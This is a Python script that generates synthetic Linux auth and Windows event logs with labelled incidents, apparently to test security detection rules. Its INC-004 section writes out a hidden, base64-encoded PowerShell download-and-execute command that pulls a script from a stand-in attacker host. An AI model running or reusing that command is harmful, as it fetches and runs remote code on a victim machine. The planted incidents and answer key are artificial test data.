"""Generate exactly 20,000 synthetic logs (10,000 Linux + 10,000 Windows).

Preserves realistic raw logs in:
  - data/raw/linux_auth.log
  - data/raw/windows_events.jsonl
Saves ground truth of injected incidents in:
  - data/ground_truth/incidents.json

Deterministic seed ensures reproducible results every time.
"""

from __future__ import annotations

import base64
import json
import random
from dataclasses import dataclass
from datetime import datetime, timedelta, timezone
from pathlib import Path
from typing import Any

PROJECT_ROOT = Path(__file__).resolve().parent.parent
RAW_DIR = PROJECT_ROOT / "data" / "raw"
GROUND_TRUTH_DIR = PROJECT_ROOT / "data" / "ground_truth"

LINUX_TARGET = 10_000
WINDOWS_TARGET = 10_000
BASE_TIME = datetime(2026, 12, 24, 0, 0, 0, tzinfo=timezone.utc)


@dataclass
class RawRecord:
    timestamp: datetime
    line: str
    incident_id: str | None = None
    role: str | None = None


def fmt_ts(dt: datetime) -> str:
    return dt.strftime("%Y-%m-%dT%H:%M:%SZ")


def build_linux_events(rng: random.Random) -> tuple[list[RawRecord], list[dict[str, Any]]]:
    records: list[RawRecord] = []
    hosts = ["web-srv-01", "app-srv-02", "db-srv-01", "proxy-01"]
    normal_users = ["devops", "r.patel", "s.iyer", "m.khan", "svc_backup", "deploy"]
    internal_ips = [f"10.10.1.{i}" for i in range(10, 60)] + [f"10.10.2.{i}" for i in range(10, 40)]

    # --- Incident INC-001: Brute force followed by success ---
    bf_start = BASE_TIME + timedelta(hours=9, minutes=14, seconds=10)
    bf_host = "web-srv-01"
    bf_user = "devops"
    bf_ip = "185.220.101.45"
    for i in range(12):
        ts = bf_start + timedelta(seconds=i * 12 + rng.randint(0, 3))
        pid = 4100 + i
        port = 54000 + i * 7
        line = (
            f"{fmt_ts(ts)} {bf_host} sshd[{pid}]: "
            f"Failed password for {bf_user} from {bf_ip} port {port} ssh2"
        )
        records.append(RawRecord(timestamp=ts, line=line, incident_id="INC-001", role="ssh_failed"))

    bf_success_ts = bf_start + timedelta(seconds=12 * 12 + 18)
    records.append(
        RawRecord(
            timestamp=bf_success_ts,
            line=(
                f"{fmt_ts(bf_success_ts)} {bf_host} sshd[4199]: "
                f"Accepted password for {bf_user} from {bf_ip} port 54199 ssh2"
            ),
            incident_id="INC-001",
            role="ssh_success",
        )
    )

    # --- Incident INC-002: New admin user on Linux (useradd + usermod to sudo) ---
    admin_ts = BASE_TIME + timedelta(hours=11, minutes=40, seconds=5)
    admin_host = "app-srv-02"
    admin_actor = "devops"
    new_admin = "sysmaint_tmp"
    records.append(
        RawRecord(
            timestamp=admin_ts,
            line=(
                f"{fmt_ts(admin_ts)} {admin_host} useradd[5210]: "
                f"new user: name={new_admin}, UID=1008, GID=1008, "
                f"home=/home/{new_admin}, shell=/bin/bash, by={admin_actor}"
            ),
            incident_id="INC-002",
            role="user_created",
        )
    )
    sudo_add_ts = admin_ts + timedelta(seconds=16)
    records.append(
        RawRecord(
            timestamp=sudo_add_ts,
            line=(
                f"{fmt_ts(sudo_add_ts)} {admin_host} usermod[5215]: "
                f"add '{new_admin}' to group 'sudo' by '{admin_actor}'"
            ),
            incident_id="INC-002",
            role="admin_group_add",
        )
    )

    # --- Benign lookalike noise (should NOT trigger brute-force alert: only 2 failures) ---
    typo_start = BASE_TIME + timedelta(hours=14, minutes=5, seconds=0)
    for i in range(2):
        ts = typo_start + timedelta(seconds=i * 15)
        records.append(
            RawRecord(
                timestamp=ts,
                line=(
                    f"{fmt_ts(ts)} web-srv-01 sshd[{6100 + i}]: "
                    f"Failed password for r.patel from 10.10.2.15 port {49120 + i} ssh2"
                ),
            )
        )
    typo_ok = typo_start + timedelta(seconds=40)
    records.append(
        RawRecord(
            timestamp=typo_ok,
            line=(
                f"{fmt_ts(typo_ok)} web-srv-01 sshd[6105]: "
                "Accepted password for r.patel from 10.10.2.15 port 49125 ssh2"
            ),
        )
    )

    # --- Benign background events to reach exact 10,000 lines ---
    sudo_cmds = [
        "/usr/bin/systemctl status nginx",
        "/usr/bin/apt-get update",
        "/usr/bin/journalctl -u postgresql -n 20",
        "/bin/cat /etc/nginx/nginx.conf",
        "/usr/bin/docker ps",
    ]
    cron_cmds = [
        "/usr/local/bin/backup.sh",
        "/usr/lib/php/sessionclean",
        "/usr/bin/certbot renew --quiet",
        "/usr/local/bin/disk_report.sh",
    ]
    service_msgs = [
        "Started Daily apt download activities.",
        "Reloading OpenBSD Secure Shell server.",
        "Finished Rotate log files.",
        "Started Monitoring service health check.",
        "Reached target Multi-User System.",
    ]

    remaining = LINUX_TARGET - len(records)
    for _ in range(remaining):
        ts = BASE_TIME + timedelta(seconds=rng.randint(0, 86_399))
        host = rng.choice(hosts)
        user = rng.choice(normal_users)
        ip = rng.choice(internal_ips)
        pid = rng.randint(1000, 32000)
        port = rng.randint(33000, 65000)
        roll = rng.random()

        if roll < 0.30:
            line = (
                f"{fmt_ts(ts)} {host} sshd[{pid}]: "
                f"Accepted publickey for {user} from {ip} port {port} ssh2"
            )
        elif roll < 0.48:
            cmd = rng.choice(sudo_cmds)
            line = (
                f"{fmt_ts(ts)} {host} sudo[{pid}]: "
                f"{user} : TTY=pts/0 ; PWD=/home/{user} ; USER=root ; COMMAND={cmd}"
            )
        elif roll < 0.72:
            cmd = rng.choice(cron_cmds)
            line = f"{fmt_ts(ts)} {host} CRON[{pid}]: ({user}) CMD ({cmd})"
        elif roll < 0.96:
            msg = rng.choice(service_msgs)
            line = f"{fmt_ts(ts)} {host} systemd[1]: {msg}"
        else:
            # Isolated single failed login from internal host (not brute force)
            line = (
                f"{fmt_ts(ts)} {host} sshd[{pid}]: "
                f"Failed password for {user} from {ip} port {port} ssh2"
            )
        records.append(RawRecord(timestamp=ts, line=line))

    records.sort(key=lambda r: r.timestamp)
    assert len(records) == LINUX_TARGET, f"Expected {LINUX_TARGET} Linux records, got {len(records)}"

    inc1_lines = [idx for idx, r in enumerate(records, start=1) if r.incident_id == "INC-001"]
    inc2_lines = [idx for idx, r in enumerate(records, start=1) if r.incident_id == "INC-002"]

    ground_truth = [
        {
            "incident_id": "INC-001",
            "type": "brute_force_then_success",
            "source_type": "linux",
            "expected_rule_id": "soc-rule-001",
            "severity": "high",
            "host": bf_host,
            "username": bf_user,
            "src_ip": bf_ip,
            "start_time": fmt_ts(bf_start),
            "end_time": fmt_ts(bf_success_ts),
            "raw_file": "data/raw/linux_auth.log",
            "raw_line_numbers": inc1_lines,
            "description": "12 failed SSH logins followed by 1 successful SSH login from 185.220.101.45 targeting devops on web-srv-01.",
        },
        {
            "incident_id": "INC-002",
            "type": "new_admin_user",
            "source_type": "linux",
            "expected_rule_id": "soc-rule-002",
            "severity": "high",
            "host": admin_host,
            "username": new_admin,
            "actor": admin_actor,
            "src_ip": None,
            "start_time": fmt_ts(admin_ts),
            "end_time": fmt_ts(sudo_add_ts),
            "raw_file": "data/raw/linux_auth.log",
            "raw_line_numbers": inc2_lines,
            "description": "New Linux user sysmaint_tmp created and added to sudo group on app-srv-02 by devops.",
        },
    ]
    return records, ground_truth


def build_windows_events(rng: random.Random) -> tuple[list[RawRecord], list[dict[str, Any]]]:
    records: list[RawRecord] = []
    hosts = ["FIN-WS-04", "HR-WS-02", "ENG-WS-01", "SALES-WS-03", "DC-01", "FILE-SRV-01"]
    users = [
        "corp\\j.sharma",
        "corp\\a.verma",
        "corp\\p.nair",
        "corp\\k.das",
        "corp\\it.helpdesk",
        "corp\\svc_sync",
    ]
    internal_ips = [f"10.10.10.{i}" for i in range(10, 80)]

    def make_jsonl(payload: dict[str, Any]) -> str:
        return json.dumps(payload, separators=(",", ":"))

    # --- Incident INC-003: New admin user on Windows (4720 + 4732) ---
    win_admin_ts = BASE_TIME + timedelta(hours=13, minutes=22, seconds=4)
    win_admin_host = "FIN-WS-04"
    win_actor = "corp\\j.sharma"
    win_new_admin = "backup_admin"

    ev_4720 = {
        "timestamp": fmt_ts(win_admin_ts),
        "channel": "Security",
        "event_id": 4720,
        "host": win_admin_host,
        "username": win_actor,
        "target_user": win_new_admin,
        "src_ip": "10.10.10.24",
        "message": f"A user account was created. Target Account: {win_new_admin}. Subject: {win_actor}",
    }
    records.append(RawRecord(timestamp=win_admin_ts, line=make_jsonl(ev_4720), incident_id="INC-003", role="user_created"))

    win_group_ts = win_admin_ts + timedelta(seconds=27)
    ev_4732 = {
        "timestamp": fmt_ts(win_group_ts),
        "channel": "Security",
        "event_id": 4732,
        "host": win_admin_host,
        "username": win_actor,
        "target_user": win_new_admin,
        "group_name": "Administrators",
        "src_ip": "10.10.10.24",
        "message": (
            f"A member was added to a security-enabled local group. "
            f"Member: {win_new_admin}. Group: Administrators. Subject: {win_actor}"
        ),
    }
    records.append(RawRecord(timestamp=win_group_ts, line=make_jsonl(ev_4732), incident_id="INC-003", role="admin_group_add"))

    # --- Incident INC-004: Suspicious PowerShell execution (4104 + 4688) ---
    ps_ts = BASE_TIME + timedelta(hours=15, minutes=48, seconds=11)
    ps_host = "HR-WS-02"
    ps_user = "corp\\a.verma"
    decoded_payload = "IEX (New-Object Net.WebClient).DownloadString('http://198.51.100.77/stage.ps1')"
    encoded_cmd = base64.b64encode(decoded_payload.encode("utf-16le")).decode("ascii")

    ev_4104 = {
        "timestamp": fmt_ts(ps_ts),
        "channel": "Microsoft-Windows-PowerShell/Operational",
        "event_id": 4104,
        "host": ps_host,
        "username": ps_user,
        "src_ip": "10.10.10.41",
        "script_block": f"powershell.exe -NoP -NonI -WindowStyle Hidden -EncodedCommand {encoded_cmd}",
        "message": "Creating Scriptblock text (1 of 1).",
    }
    records.append(RawRecord(timestamp=ps_ts, line=make_jsonl(ev_4104), incident_id="INC-004", role="powershell_exec"))

    ps_proc_ts = ps_ts + timedelta(seconds=9)
    ev_4688 = {
        "timestamp": fmt_ts(ps_proc_ts),
        "channel": "Security",
        "event_id": 4688,
        "host": ps_host,
        "username": ps_user,
        "src_ip": "10.10.10.41",
        "process_name": "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
        "command_line": (
            "powershell.exe -NoP -NonI -WindowStyle Hidden -Command "
            f"\"{decoded_payload}\""
        ),
        "message": "A new process has been created.",
    }
    records.append(RawRecord(timestamp=ps_proc_ts, line=make_jsonl(ev_4688), incident_id="INC-004", role="process_create"))

    # --- Benign lookalike noise (non-admin user creation should NOT trigger admin rule) ---
    intern_ts = BASE_TIME + timedelta(hours=10, minutes=12, seconds=0)
    ev_intern_create = {
        "timestamp": fmt_ts(intern_ts),
        "channel": "Security",
        "event_id": 4720,
        "host": "DC-01",
        "username": "corp\\it.helpdesk",
        "target_user": "intern_temp",
        "src_ip": "10.10.10.12",
        "message": "A user account was created. Target Account: intern_temp. Subject: corp\\it.helpdesk",
    }
    records.append(RawRecord(timestamp=intern_ts, line=make_jsonl(ev_intern_create)))
    ev_intern_grp = {
        "timestamp": fmt_ts(intern_ts + timedelta(seconds=14)),
        "channel": "Security",
        "event_id": 4732,
        "host": "DC-01",
        "username": "corp\\it.helpdesk",
        "target_user": "intern_temp",
        "group_name": "Interns",
        "src_ip": "10.10.10.12",
        "message": "A member was added to a security-enabled local group. Member: intern_temp. Group: Interns.",
    }
    records.append(RawRecord(timestamp=intern_ts + timedelta(seconds=14), line=make_jsonl(ev_intern_grp)))

    # --- Benign background events to reach exact 10,000 lines ---
    benign_processes = [
        ("C:\\Program Files\\Microsoft Office\\root\\Office16\\WINWORD.EXE", "WINWORD.EXE /n report.docx"),
        ("C:\\Program Files\\Google\\Chrome\\Application\\chrome.exe", "chrome.exe --type=renderer"),
        ("C:\\Windows\\System32\\notepad.exe", "notepad.exe notes.txt"),
        ("C:\\Windows\\System32\\svchost.exe", "svchost.exe -k netsvcs"),
        ("C:\\Windows\\System32\\ipconfig.exe", "ipconfig.exe /all"),
    ]
    benign_ps = [
        "Get-Service -Name Spooler | Select-Object Name, Status",
        "Get-Process | Sort-Object CPU -Descending | Select-Object -First 5",
        "Get-EventLog -LogName Application -Newest 10",
        "Test-Connection -ComputerName FILE-SRV-01 -Count 2",
        "Get-Date -Format 'yyyy-MM-dd HH:mm:ss'",
    ]
    services = ["Windows Update", "Print Spooler", "Background Intelligent Transfer Service", "DHCP Client"]

    remaining = WINDOWS_TARGET - len(records)
    for _ in range(remaining):
        ts = BASE_TIME + timedelta(seconds=rng.randint(0, 86_399))
        host = rng.choice(hosts)
        user = rng.choice(users)
        ip = rng.choice(internal_ips)
        roll = rng.random()

        if roll < 0.34:
            payload = {
                "timestamp": fmt_ts(ts),
                "channel": "Security",
                "event_id": 4624,
                "host": host,
                "username": user,
                "src_ip": ip,
                "logon_type": rng.choice([2, 3, 7]),
                "message": "An account was successfully logged on.",
            }
        elif roll < 0.56:
            payload = {
                "timestamp": fmt_ts(ts),
                "channel": "Security",
                "event_id": 4634,
                "host": host,
                "username": user,
                "src_ip": "-",
                "message": "An account was logged off.",
            }
        elif roll < 0.78:
            proc, cmd = rng.choice(benign_processes)
            payload = {
                "timestamp": fmt_ts(ts),
                "channel": "Security",
                "event_id": 4688,
                "host": host,
                "username": user,
                "src_ip": "-",
                "process_name": proc,
                "command_line": cmd,
                "message": "A new process has been created.",
            }
        elif roll < 0.88:
            payload = {
                "timestamp": fmt_ts(ts),
                "channel": "System",
                "event_id": 7036,
                "host": host,
                "username": "NT AUTHORITY\\SYSTEM",
                "src_ip": "-",
                "service_name": rng.choice(services),
                "state": rng.choice(["running", "stopped"]),
                "message": "Service entered a new state.",
            }
        elif roll < 0.96:
            payload = {
                "timestamp": fmt_ts(ts),
                "channel": "Microsoft-Windows-PowerShell/Operational",
                "event_id": 4104,
                "host": host,
                "username": user,
                "src_ip": "-",
                "script_block": rng.choice(benign_ps),
                "message": "Creating Scriptblock text (1 of 1).",
            }
        else:
            payload = {
                "timestamp": fmt_ts(ts),
                "channel": "Security",
                "event_id": 4625,
                "host": host,
                "username": user,
                "src_ip": ip,
                "message": "An account failed to log on.",
            }

        records.append(RawRecord(timestamp=ts, line=make_jsonl(payload)))

    records.sort(key=lambda r: r.timestamp)
    assert len(records) == WINDOWS_TARGET, f"Expected {WINDOWS_TARGET} Windows records, got {len(records)}"

    inc3_lines = [idx for idx, r in enumerate(records, start=1) if r.incident_id == "INC-003"]
    inc4_lines = [idx for idx, r in enumerate(records, start=1) if r.incident_id == "INC-004"]

    ground_truth = [
        {
            "incident_id": "INC-003",
            "type": "new_admin_user",
            "source_type": "windows",
            "expected_rule_id": "soc-rule-002",
            "severity": "high",
            "host": win_admin_host,
            "username": win_new_admin,
            "actor": win_actor,
            "src_ip": "10.10.10.24",
            "start_time": fmt_ts(win_admin_ts),
            "end_time": fmt_ts(win_group_ts),
            "raw_file": "data/raw/windows_events.jsonl",
            "raw_line_numbers": inc3_lines,
            "description": "Windows user backup_admin created (4720) and added to Administrators group (4732) on FIN-WS-04 by corp\\j.sharma.",
        },
        {
            "incident_id": "INC-004",
            "type": "suspicious_powershell",
            "source_type": "windows",
            "expected_rule_id": "soc-rule-003",
            "severity": "high",
            "host": ps_host,
            "username": ps_user,
            "src_ip": "10.10.10.41",
            "start_time": fmt_ts(ps_ts),
            "end_time": fmt_ts(ps_proc_ts),
            "raw_file": "data/raw/windows_events.jsonl",
            "raw_line_numbers": inc4_lines,
            "description": "Hidden encoded PowerShell script block (4104) and WebClient DownloadString execution (4688) on HR-WS-02 by corp\\a.verma.",
        },
    ]
    return records, ground_truth


def generate_all(seed: int = 42) -> dict[str, Any]:
    rng = random.Random(seed)
    RAW_DIR.mkdir(parents=True, exist_ok=True)
    GROUND_TRUTH_DIR.mkdir(parents=True, exist_ok=True)

    linux_records, linux_gt = build_linux_events(rng)
    windows_records, windows_gt = build_windows_events(rng)

    linux_path = RAW_DIR / "linux_auth.log"
    windows_path = RAW_DIR / "windows_events.jsonl"
    gt_path = GROUND_TRUTH_DIR / "incidents.json"

    with linux_path.open("w", encoding="utf-8", newline="\n") as fh:
        for rec in linux_records:
            fh.write(rec.line + "\n")

    with windows_path.open("w", encoding="utf-8", newline="\n") as fh:
        for rec in windows_records:
            fh.write(rec.line + "\n")

    ground_truth_doc = {
        "dataset_version": "day1-v1",
        "seed": seed,
        "generated_at": fmt_ts(datetime.now(timezone.utc)),
        "counts": {
            "linux_events": len(linux_records),
            "windows_events": len(windows_records),
            "total_events": len(linux_records) + len(windows_records),
        },
        "benign_lookalikes": [
            {
                "source_type": "linux",
                "host": "web-srv-01",
                "username": "r.patel",
                "src_ip": "10.10.2.15",
                "note": "Only 2 failed SSH logins before success (below brute-force threshold of 5).",
            },
            {
                "source_type": "windows",
                "host": "DC-01",
                "username": "intern_temp",
                "group_name": "Interns",
                "note": "Non-admin user added to Interns group (not privileged Administrators).",
            },
        ],
        "incidents": linux_gt + windows_gt,
    }
    gt_path.write_text(json.dumps(ground_truth_doc, indent=2), encoding="utf-8")

    return {
        "linux_events": len(linux_records),
        "windows_events": len(windows_records),
        "total_events": len(linux_records) + len(windows_records),
        "incidents": len(ground_truth_doc["incidents"]),
        "linux_path": str(linux_path),
        "windows_path": str(windows_path),
        "ground_truth_path": str(gt_path),
    }


if __name__ == "__main__":
    result = generate_all()
    print(json.dumps(result, indent=2))
